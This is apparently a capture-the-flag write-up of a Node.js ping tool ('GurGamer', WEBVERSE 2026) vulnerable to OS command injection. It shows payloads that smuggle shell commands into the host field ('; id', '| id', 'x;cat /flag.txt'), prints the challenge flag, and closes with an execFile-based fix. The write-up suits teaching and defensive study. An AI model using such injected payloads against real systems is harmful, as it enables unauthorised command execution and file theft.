# GurGamer — OS Command Injection

**Platform:** WEBVERSE 2026  
**Category:** Web Exploitation  
**Vulnerability:** OS Command Injection  
**Technology:** Node.js / Express  
**Flag:** `WEBVERSE{1fca996fe3b27ed44ec0f03ba1bcbf24}`

---

## 1. Challenge Overview

GurGamer is a game-server hosting panel that includes a server connectivity testing feature.

The application provides a tool called **Server Query**, which allows users to enter a hostname or IP address and check connectivity.

The interface mentioned that it would ping the supplied host from an edge server.

This functionality caught my attention because network diagnostic tools often execute operating system commands using user-provided input.

## 2. Analyzing the Frontend

I opened the browser's developer tools and inspected the JavaScript file:

```text
/assets/js/app.js
```

The frontend revealed that the application constructed a ping command:

```bash
ping -c 1 -W 2 <host>
```

It then sent the supplied host to the backend through:

```text
POST /api/probe
```

The request body looked like:

```json
{
  "host": "127.0.0.1"
}
```

The API response also returned the constructed command.

For example:

```json
{
  "ok": false,
  "command": "ping -c 1 -W 2 127.0.0.1",
  "output": "ping: socktype: SOCK_RAW\n..."
}
```

This suggested that the backend might be executing a shell command using the supplied hostname.

## 3. Testing for Command Injection

I started with a basic command injection payload:

```text
127.0.0.1; id
```

The backend executed the additional command and returned:

```text
uid=1100(gurgamer) gid=1100(gurgamer) groups=1100(gurgamer)
```

This confirmed that arbitrary operating system commands could be executed.

I also tested:

```text
127.0.0.1 | id
```

This worked as well.

However:

```text
127.0.0.1 && id
```

did not produce the expected output.

The reason was that the ping command exited with a non-zero status, causing the `&&` operator to skip the second command.

The semicolon was more reliable because it executes the next command regardless of the previous command's exit status.

## 4. Understanding the Injection Point

The vulnerable command construction effectively behaved like:

```javascript
const command = `ping -c 1 -W 2 ${host}`;
```

If this string is passed to a shell, shell metacharacters inside `host` can alter the command execution flow.

For example:

```text
x; id
```

would effectively execute:

```bash
ping -c 1 -W 2 x; id
```

The first command may fail, but the second command still executes.

Interestingly, the ping utility itself reported permission errors because the challenge container lacked the required raw socket capability.

This did not prevent the injected command from executing.

## 5. Retrieving the Flag

After confirming command execution, I submitted the following request:

```bash
curl -X POST "https://7fafc6e1-8469-gurgamer-d5e2f.mystery-challenges.webverselabs-pro.com/api/probe" \
  -H 'Content-Type: application/json' \
  -d '{"host":"x;cat /flag.txt"}'
```

The server returned:

```json
{
  "ok": true,
  "command": "ping -c 1 -W 2 x;cat /flag.txt",
  "output": "WEBVERSE{1fca996fe3b27ed44ec0f03ba1bcbf24}\nping: socktype: SOCK_RAW\n..."
}
```

The flag was successfully retrieved.

## 6. Final Flag

```text
WEBVERSE{1fca996fe3b27ed44ec0f03ba1bcbf24}
```

## 7. Root Cause

The backend appears to construct a shell command using direct string interpolation.

The vulnerability occurs when untrusted input is passed into a shell command without proper separation or validation.

Shell metacharacters such as:

```text
;
|
&&
```

can change how commands are interpreted and executed.

## 8. Recommended Fix

Avoid executing shell commands using dynamically constructed strings.

In Node.js, use `execFile()` with a separate argument array:

```javascript
const { execFile } = require('child_process');

execFile(
    'ping',
    ['-c', '1', '-W', '2', host],
    {
        timeout: 5000,
        shell: false
    },
    (error, stdout, stderr) => {
        if (error) {
            return console.error(error);
        }

        console.log(stdout);
    }
);
```

Additional security measures:

- Validate hostnames and IP addresses.
- Reject inputs beginning with `-` to prevent option injection.
- Set command execution timeouts.
- Run the application with minimum required privileges.
- Never pass untrusted input into a shell command string.

## 9. Key Takeaway

This challenge demonstrated how OS Command Injection can turn a seemingly harmless network diagnostic feature into arbitrary command execution.

The key lesson is: **Pass user input as command arguments, not as part of a shell command string.**

---

**Flag:** `WEBVERSE{1fca996fe3b27ed44ec0f03ba1bcbf24}`
